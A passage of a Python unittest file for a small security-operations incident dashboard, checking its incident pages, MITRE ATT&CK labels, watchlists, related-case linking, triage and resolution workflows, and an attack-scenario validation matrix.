        self.assertIn(f"{created['id']}-report.pdf", pdf_response.headers["Content-Disposition"])
        self.assertIn(b"MiniSOC Incident Report", pdf_response.data)
        self.assertIn(b"MITRE ATT&CK Technique: T1110 Brute Force", pdf_response.data)

    def test_known_alert_type_renders_analyst_guidance(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Recommended Next Actions", html)
        self.assertIn("Review failed login count, usernames, and source IP reputation.", html)
        self.assertIn("Confirm whether any successful SSH login followed the failures.", html)

    def test_unknown_alert_type_uses_generic_analyst_guidance(self):
        self.assertEqual(
            analyst_guidance("UNMAPPED_ALERT")[0],
            "Review the alert timeline and raw evidence for trigger context.",
        )
        created = incident.update_incident(
            self.alert("UNMAPPED_ALERT", "MEDIUM"),
            [{"time": "10:00:00", "event": "unknown"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Recommended Next Actions", html)
        self.assertIn("Review the alert timeline and raw evidence for trigger context.", html)
        self.assertIn("Document findings and set disposition before resolving or suppressing.", html)

    def test_incident_detail_still_renders_normal_case_context(self):
        created = incident.update_incident(
            self.alert("PORT_SCAN", "MEDIUM", ip="203.0.113.50", user="scanner"),
            [{"time": "10:00:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Case Summary", html)
        self.assertIn("Watchlist Context", html)
        self.assertIn("Related Cases", html)
        self.assertIn("Analyst Notes", html)
        self.assertIn("PORT_SCAN", html)

    def test_dashboard_renders_enriched_mitre_info(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            page_response = client.get("/incidents")
            data_response = client.get("/dashboard/data")

        html = page_response.get_data(as_text=True)
        self.assertEqual(page_response.status_code, 200)
        self.assertIn("<th>Context</th>", html)
        self.assertNotIn("<th>MITRE</th>", html)
        self.assertNotIn("<th>Alert</th>", html)
        self.assertNotIn("<th>User</th>", html)
        self.assertNotIn("<th>IP</th>", html)
        self.assertNotIn("<th>Watchlist</th>", html)
        self.assertIn("T1110", html)
        self.assertIn("Brute Force", html)
        self.assertIn('["Case", "Summary", "Priority", "Status", "Severity", "Triage", "Owner", "Context", "Updated", "Recommendation", "Disposition", "Seen", "SLA"]', html)

        payload = data_response.get_json()
        self.assertEqual(payload["incidents"][0]["mitre"]["tactic"], "Credential Access")
        self.assertEqual(payload["incidents"][0]["mitre"]["technique_id"], "T1110")
        self.assertEqual(payload["incidents"][0]["mitre"]["technique_name"], "Brute Force")

    def test_first_time_incident_has_zero_recurrence_counts(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        recurrence = response.get_json()["incidents"][0]["recurrence"]
        self.assertEqual(recurrence["previous_ip_cases"], 0)
        self.assertEqual(recurrence["previous_user_cases"], 0)
        self.assertFalse(recurrence["seen_before"])

    def test_repeated_ip_and_user_recurrence_counts_exclude_current_case(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("PORT_SCAN", "HIGH", ip="203.0.113.10", user="operator"),
            [{"time": "10:01:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", ip="203.0.113.11", user="analyst"),
            [{"time": "10:02:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        incidents = {
            item["id"]: item
            for item in response.get_json()["incidents"]
        }
        self.assertEqual(incidents["CASE-000001"]["recurrence"]["previous_ip_cases"], 1)
        self.assertEqual(incidents["CASE-000001"]["recurrence"]["previous_user_cases"], 1)
        self.assertTrue(incidents["CASE-000001"]["recurrence"]["seen_before"])
        self.assertEqual(incidents["CASE-000002"]["recurrence"]["previous_ip_cases"], 1)
        self.assertEqual(incidents["CASE-000002"]["recurrence"]["previous_user_cases"], 0)
        self.assertEqual(incidents["CASE-000003"]["recurrence"]["previous_ip_cases"], 0)
        self.assertEqual(incidents["CASE-000003"]["recurrence"]["previous_user_cases"], 1)

    def test_incident_detail_renders_recurrence_info(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("PORT_SCAN", "HIGH", ip="203.0.113.10", user="operator"),
            [{"time": "10:01:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000002")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Seen Before", html)
        self.assertIn("Previous IP Cases", html)
        self.assertIn("Previous User Cases", html)
        self.assertIn("<dd>Yes</dd>", html)
        self.assertIn("<dd>1</dd>", html)

    def test_first_time_incident_has_no_related_cases(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000001")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Related Cases", html)
        self.assertIn("No related cases found.", html)

    def test_related_case_same_ip_appears(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("PORT_SCAN", "HIGH", ip="203.0.113.10", user="operator"),
            [{"time": "10:01:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000002")

        html = response.get_data(as_text=True)
        self.assertIn("CASE-000001", html)
        self.assertIn("SSH_BRUTE_FORCE", html)
        self.assertIn("Same IP", html)

    def test_related_case_same_user_appears(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", ip="203.0.113.11", user="analyst"),
            [{"time": "10:01:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000002")

        html = response.get_data(as_text=True)
        self.assertIn("CASE-000001", html)
        self.assertIn("SSH_BRUTE_FORCE", html)
        self.assertIn("Same User", html)

    def test_related_case_same_ip_and_user_relation_is_combined(self):
        relation = related_case_relation(
            {"ip": "203.0.113.10", "user": "analyst"},
            {"ip": "203.0.113.10", "user": "analyst"},
        )

        self.assertEqual(relation, "Same IP + User")

    def test_related_cases_exclude_current_incident(self):
        first = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL", ip="203.0.113.10", user="analyst"),
            [{"time": "10:01:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{first['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(html.count(f">{first['id']}</a>"), 0)
        self.assertIn("No related cases found.", html)

    def test_incident_detail_renders_related_cases(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("PORT_SCAN", "HIGH", ip="203.0.113.10", user="operator"),
            [{"time": "10:01:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000002")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Related Cases", html)
        self.assertIn('href="/incidents/CASE-000001"', html)
        self.assertIn("SSH_BRUTE_FORCE · HIGH · OPEN", html)

    def test_watchlist_entry_persistence(self):
        entry = incident.create_watchlist_entry("IP", "203.0.113.10", reason="Known scanner")

        entries = incident.list_watchlist_entries()
        self.assertEqual(entry["id"], 1)
        self.assertEqual(entries, [entry])
        self.assertEqual(entries[0]["type"], "IP")
        self.assertEqual(entries[0]["value"], "203.0.113.10")
        self.assertEqual(entries[0]["reason"], "Known scanner")
        self.assertIn("created_at", entries[0])

    def test_watchlisted_ip_match(self):
        incident.create_watchlist_entry("IP", "203.0.113.10", reason="Priority source")
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        watchlist = response.get_json()["incidents"][0]["watchlist"]
        self.assertTrue(watchlist["is_watchlisted"])
        self.assertEqual(watchlist["label"], "IP: 203.0.113.10")
        self.assertEqual(watchlist["matches"][0]["reason"], "Priority source")

    def test_watchlisted_user_match(self):
        incident.create_watchlist_entry("User", "analyst", reason="Repeated target")
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", ip="203.0.113.20", user="analyst"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        watchlist = response.get_json()["incidents"][0]["watchlist"]
        self.assertTrue(watchlist["is_watchlisted"])
        self.assertEqual(watchlist["label"], "User: analyst")
        self.assertEqual(watchlist["matches"][0]["reason"], "Repeated target")

    def test_incidents_page_renders_watchlist_signal(self):
        incident.create_watchlist_entry("IP", "203.0.113.10", reason="Priority source")
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("<th>Context</th>", html)
        self.assertNotIn("<th>Watchlist</th>", html)
        self.assertIn('class="context-watchlist">IP: 203.0.113.10</span>', html)
        self.assertIn("incident.watchlist.label", html)

    def test_validation_matrix_page_loads_with_current_detection_scenarios(self):
        with dashboard_app.test_client() as client:
            response = client.get("/validation-matrix")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Attack Validation Matrix", html)
        self.assertIn('class="soc-sidebar"', html)
        self.assertIn('href="/validation-matrix"', html)
        self.assertIn("Total Scenarios", html)
        self.assertIn("<strong>10</strong>", html)
        self.assertIn("Passed", html)
        self.assertIn("<strong>6</strong>", html)
        self.assertIn("Review", html)
        self.assertIn("<strong>2</strong>", html)
        self.assertIn("Not Tested", html)
        self.assertIn("not live detection results", html)
        self.assertIn("Nmap port scan", html)
        self.assertIn("SSH brute force", html)
        self.assertIn("Successful login + privilege escalation", html)
        self.assertIn("Lateral movement over SSH/SCP", html)
        self.assertIn("Data exfiltration attempt", html)
        self.assertIn("Confirmed exfiltration after compromise", html)
        self.assertIn("Internal scanner false positive", html)
        self.assertIn("Suspicious outbound callback", html)
        self.assertIn("Persistence via authorized_keys", html)
        self.assertIn("Cron persistence", html)
        self.assertIn("PORT_SCAN", html)
        self.assertIn("SSH_BRUTE_FORCE", html)
        self.assertIn("PRIVILEGE_ESCALATION", html)
        self.assertIn("LATERAL_MOVEMENT_SSH", html)
        self.assertIn("SUSPICIOUS_OUTBOUND_CALLBACK", html)
        self.assertIn("DATA_EXFILTRATION_CONFIRMED", html)
        self.assertIn("<th>MITRE</th>", html)
        self.assertIn("<th>Status</th>", html)
        self.assertNotIn("<th>Detected</th>", html)
        self.assertNotIn("<th>Partial</th>", html)
        self.assertNotIn("<th>Missed</th>", html)
        self.assertIn('class="status-badge status-pass">PASS</span>', html)
        self.assertIn('class="status-badge status-review">REVIEW</span>', html)
        self.assertIn('class="status-badge status-not-tested">NOT TESTED</span>', html)
        self.assertIn("<th>Notes</th>", html)

    def test_dashboard_links_to_validation_matrix(self):
        with dashboard_app.test_client() as client:
            response = client.get("/")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn('href="/validation-matrix"', html)
        self.assertIn("Validation Matrix", html)

    def test_incident_detail_renders_watchlist_info(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.create_watchlist_entry("User", "analyst", reason="VIP account")

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Watchlist Context", html)
        self.assertIn("User: analyst", html)
        self.assertIn("VIP account", html)
        self.assertIn("Watchlist User", html)
        self.assertIn("Watchlist IP", html)

    def test_incident_detail_can_create_watchlist_entries(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.post(
                f"/incidents/{created['id']}/watchlist",
                data={"type": "IP", "reason": "Escalate recurring source"},
                follow_redirects=True,
            )

        entries = incident.list_watchlist_entries()
        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(entries[0]["type"], "IP")
        self.assertEqual(entries[0]["value"], "203.0.113.10")
        self.assertEqual(entries[0]["reason"], "Escalate recurring source")
        self.assertIn("Escalate recurring source", html)

    def test_watchlist_management_page_loads(self):
        with dashboard_app.test_client() as client:
            response = client.get("/watchlist")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Watchlist Management", html)
        self.assertIn("No watchlist entries.", html)

    def test_watchlist_management_renders_entries_newest_first(self):
        first = incident.create_watchlist_entry("IP", "203.0.113.10", reason="Known scanner")
        second = incident.create_watchlist_entry("User", "analyst", reason="Sensitive account")

        with dashboard_app.test_client() as client:
            response = client.get("/watchlist")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("<th>ID</th>", html)
        self.assertIn("<th>Type</th>", html)
        self.assertIn("<th>Value</th>", html)
        self.assertIn("<th>Reason</th>", html)
        self.assertIn("<th>Created</th>", html)
        self.assertIn(f"<td>{first['id']}</td>", html)
        self.assertIn("203.0.113.10", html)
        self.assertIn("Known scanner", html)
        self.assertIn(f"<td>{second['id']}</td>", html)
        self.assertIn("analyst", html)
        self.assertLess(html.index("Sensitive account"), html.index("Known scanner"))

    def test_watchlist_management_can_delete_entry(self):
        entry = incident.create_watchlist_entry("IP", "203.0.113.10", reason="Known scanner")

        with dashboard_app.test_client() as client:
            response = client.post(
                f"/watchlist/{entry['id']}/delete",
                follow_redirects=True,
            )

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(incident.list_watchlist_entries(), [])
        self.assertIn("No watchlist entries.", html)
        self.assertNotIn("Known scanner", html)

    def test_deleted_watchlist_entry_no_longer_matches_incidents(self):
        entry = incident.create_watchlist_entry("IP", "203.0.113.10", reason="Known scanner")
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            client.post(f"/watchlist/{entry['id']}/delete")
            response = client.get("/dashboard/data")

        watchlist = response.get_json()["incidents"][0]["watchlist"]
        self.assertFalse(watchlist["is_watchlisted"])
        self.assertEqual(watchlist["label"], "Clear")
        self.assertEqual(watchlist["matches"], [])

    def test_incidents_page_renders_recurrence_signal(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("PORT_SCAN", "HIGH", ip="203.0.113.10", user="operator"),
            [{"time": "10:01:00", "event": "port_scan"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("<th>Seen</th>", html)
        self.assertIn(">Repeat</td>", html)
        self.assertIn('incident.recurrence.seen_before ? "Repeat" : "New"', html)

    def test_mitre_templates_do_not_render_duplicate_leftovers(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            dashboard_response = client.get("/")
            detail_response = client.get("/incidents/CASE-000001")

        dashboard_html = dashboard_response.get_data(as_text=True)
        detail_html = detail_response.get_data(as_text=True)
        self.assertEqual(detail_html.count("<dt>MITRE Tactic</dt>"), 1)
        self.assertEqual(detail_html.count("<dt>MITRE Technique</dt>"), 1)
        self.assertNotIn("<dt>MITRE</dt>", detail_html)

    def test_incident_detail_activity_feed_renders_key_lifecycle_actions(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        incident.assign_owner(created["id"], "tier1")
        incident.override_severity(created["id"], "HIGH")
        incident.update_disposition(created["id"], "BENIGN_POSITIVE")
        incident.resolve_incident(created["id"], resolution_reason="AUTHORIZED_ACTIVITY")
        incident.reopen_incident(created["id"])

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Incident Activity", html)
        self.assertIn("Incident Created", html)
        self.assertIn("Owner Changed", html)
        self.assertIn("Severity Changed", html)
        self.assertIn("Disposition Changed", html)
        self.assertIn("Resolved", html)
        self.assertIn("Reopened", html)
        self.assertIn("Owner changed from Unassigned to tier1", html)
        self.assertIn("Severity changed from MEDIUM to HIGH", html)
        self.assertIn("Disposition changed from UNTRIAGED to BENIGN_POSITIVE", html)

    def test_incident_detail_keeps_notes_visible_and_distinct(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.add_note(created["id"], "Analyst verified VPN source")

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Analyst Notes", html)
        self.assertIn("Analyst verified VPN source", html)
        self.assertIn("Incident Activity", html)
        self.assertIn("Analyst Note", html)

    def test_incident_detail_activity_summary_counts_render(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        incident.add_note(created["id"], "First analyst note")
        incident.add_note(created["id"], "Second analyst note")

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Lifecycle Events", html)
        self.assertIn("Analyst Notes", html)
        self.assertIn("<strong>2</strong>", html)
        self.assertIn("<strong>3</strong>", html)

    def test_incident_detail_renders_grouped_investigation_timeline(self):
        alert = self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL")
        alert["start"] = "10:00:00"
        alert["end"] = "10:02:05"
        created = incident.update_incident(
            alert,
            [
                {"time": "10:00:00", "event": "success_login"},
                {"time": "10:01:00", "event": "privilege_escalation"},
                {"time": "10:02:05", "event": "persistence"},
            ],
            success=True,
            compromise=True,
        )
        incident.add_note(created["id"], "Confirmed sudo escalation requires containment")

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        for heading in (
            "Authentication",
            "Privilege escalation",
            "Persistence",
            "Lateral movement",
            "Exfiltration",
            "Analyst actions",
        ):
            self.assertIn(f"<h3>{heading}</h3>", html)
        self.assertIn("Successful authentication observed", html)
        self.assertIn("Privilege escalation activity observed", html)
        self.assertIn("Persistence behavior observed", html)
        self.assertIn("Analyst Note Added", html)
        self.assertIn("Confirmed sudo escalation requires containment", html)
        self.assertIn("<dt>First Seen</dt><dd>10:00:00</dd>", html)
        self.assertIn("<dt>Last Seen</dt><dd>10:02:05</dd>", html)
        self.assertIn("<dt>Duration</dt><dd>2m 5s</dd>", html)
        self.assertIn("IOC Quick Copy", html)
        self.assertIn('data-copy-value="203.0.113.10"', html)
        self.assertIn('data-copy-value="analyst"', html)
        self.assertIn("<span>Hostname</span>", html)

    def test_grouped_timeline_sections_use_normalized_entry_schema(self):
        sections = grouped_timeline_sections(
            {
                "alert_type": "HOST_COMPROMISE_CRITICAL",
                "start": "10:00:00",
                "timeline": [
                    {"time": "10:00:00", "event": "success_login"},
                    {"time": "10:01:00", "event": "privilege_escalation", "detail": "sudo root"},
                ],
                "notes": [{"time": "10:02:00", "note": "Escalated to tier2"}],
                "history": [{"time": "10:03:00", "action": "resolved", "message": "Closed"}],
            }
        )

        self.assertTrue(sections)
        for section in sections:
            self.assertEqual(set(section), {"name", "entries"})
            for entry in section["entries"]:
                self.assertEqual(set(entry), {"time", "summary", "detail", "section"})
                self.assertEqual(entry["section"], section["name"])

    def test_incident_detail_renders_same_alert_family_related_incidents(self):
        incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.10", user="analyst"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.update_incident(
            self.alert("SSH_PASSWORD_SPRAY", "HIGH", ip="203.0.113.20", user="operator"),
            [{"time": "10:01:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get("/incidents/CASE-000002")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Related Incidents", html)
        self.assertIn("<h3>Same Alert Family</h3>", html)
        self.assertIn('href="/incidents/CASE-000001"', html)
        self.assertIn("Same Alert Family", html)

    def test_dashboard_owner_reopen_and_severity_use_incident_lifecycle(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        incident.resolve_incident(created["id"])

        with dashboard_app.test_client() as client:
            owner_response = client.post(
                f"/incidents/{created['id']}/owner",
                data={"owner": "tier2"},
            )
            severity_response = client.post(
                f"/incidents/{created['id']}/severity",
                data={"severity": "HIGH"},
            )
            reopen_response = client.post(f"/incidents/{created['id']}/reopen")

        self.assertEqual(owner_response.status_code, 302)
        self.assertEqual(severity_response.status_code, 302)
        self.assertEqual(reopen_response.status_code, 302)

        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["owner"], "tier2")
        self.assertEqual(loaded["severity"], "HIGH")
        self.assertEqual(loaded["status"], "OPEN")
        self.assertEqual(
            [entry["action"] for entry in loaded["history"][-3:]],
            ["owner_changed", "severity_changed", "reopened"],
        )

    def test_incident_detail_quick_assign_to_me_updates_owner(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            detail_response = client.get(f"/incidents/{created['id']}")
            owner_response = client.post(
                f"/incidents/{created['id']}/owner",
                data={"owner": "analyst"},
            )

        html = detail_response.get_data(as_text=True)
        self.assertEqual(detail_response.status_code, 200)
        self.assertEqual(owner_response.status_code, 302)
        self.assertIn("Assign to me", html)
        self.assertIn("Mark as INVESTIGATING", html)
        self.assertIn("Mark as RESOLVED", html)

        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["owner"], "analyst")

    def test_dashboard_disposition_update_uses_incident_lifecycle(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            detail_response = client.get(f"/incidents/{created['id']}")
            update_response = client.post(
                f"/incidents/{created['id']}/disposition",
                data={"disposition": "BENIGN_POSITIVE"},
            )
            updated_detail_response = client.get(f"/incidents/{created['id']}")
            invalid_response = client.post(
                f"/incidents/{created['id']}/disposition",
                data={"disposition": "UNKNOWN"},
            )
            invalid_resolve_response = client.post(
                f"/incidents/{created['id']}/resolve",
                data={"resolution_reason": "UNKNOWN"},
            )

        self.assertEqual(detail_response.status_code, 200)
        detail_html = detail_response.get_data(as_text=True)
        self.assertIn("NEEDS_REVIEW", detail_html)
        self.assertIn("UNTRIAGED", detail_html)
        self.assertIn("Mark as TRUE_POSITIVE", detail_html)
        self.assertIn("Mark as FALSE_POSITIVE", detail_html)
        self.assertIn("Mark as BENIGN_POSITIVE", detail_html)
        self.assertEqual(update_response.status_code, 302)
        updated_detail_html = updated_detail_response.get_data(as_text=True)
        self.assertIn("disposition-badge benign-positive", updated_detail_html)
        self.assertIn("decision-btn benign-positive selected", updated_detail_html)
        self.assertEqual(invalid_response.status_code, 400)
        self.assertEqual(invalid_resolve_response.status_code, 400)

        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["disposition"], "BENIGN_POSITIVE")
        self.assertEqual(loaded["history"][-1]["action"], "disposition_changed")

    def test_dashboard_resolve_requires_resolution_reason(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            missing_response = client.post(f"/incidents/{created['id']}/resolve", data={})
            unset_response = client.post(
                f"/incidents/{created['id']}/resolve",
                data={"resolution_reason": "UNSET"},
            )
            valid_response = client.post(
                f"/incidents/{created['id']}/resolve",
                data={"resolution_reason": "AUTHORIZED_ACTIVITY"},
            )

        self.assertEqual(missing_response.status_code, 400)
        self.assertEqual(unset_response.status_code, 400)
        self.assertEqual(valid_response.status_code, 302)

        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["status"], "RESOLVED")
        self.assertEqual(loaded["resolution_reason"], "AUTHORIZED_ACTIVITY")

    def test_dashboard_bulk_actions_use_incident_lifecycle(self):
        first = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", ip="203.0.113.20", user="analyst"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        second = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.21", user="operator"),
            [{"time": "10:01:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            owner_response = client.post(
                "/incidents/bulk/owner",
                data={
                    "incident_ids": [first["id"], second["id"]],
                    "owner": "tier3",
                },
            )
            resolve_response = client.post(
                "/incidents/bulk/resolve",
                data={"incident_ids": [first["id"], second["id"]]},
            )

        self.assertEqual(owner_response.status_code, 200)
        self.assertEqual(resolve_response.status_code, 200)
        self.assertEqual(set(owner_response.get_json()["updated"]), {first["id"], second["id"]})
        self.assertEqual(set(resolve_response.get_json()["updated"]), {first["id"], second["id"]})

        first_loaded = incident.get_incident(first["id"])
        second_loaded = incident.get_incident(second["id"])
        self.assertEqual(first_loaded["owner"], "tier3")
        self.assertEqual(second_loaded["owner"], "tier3")
        self.assertEqual(first_loaded["status"], "RESOLVED")
        self.assertEqual(second_loaded["status"], "RESOLVED")
        self.assertEqual(first_loaded["history"][-1]["action"], "resolved")
        self.assertEqual(first_loaded["notes"][-1]["note"], "Resolved from dashboard bulk action")

    def test_dashboard_data_pins_critical_incidents_and_exposes_ops_fields(self):
        critical = incident.update_incident(
            self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL", ip="203.0.113.11", user="root"),
            [{"time": "10:00:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )
        high = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.12", user="operator"),
            [{"time": "10:01:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.assign_owner(high["id"], "tier1")

        with dashboard_app.test_client() as client:
            response = client.get("/dashboard/data")

        self.assertEqual(response.status_code, 200)
        payload = response.get_json()

        self.assertEqual(payload["incidents"][0]["id"], critical["id"])
        self.assertEqual(payload["incidents"][0]["severity"], "CRITICAL")
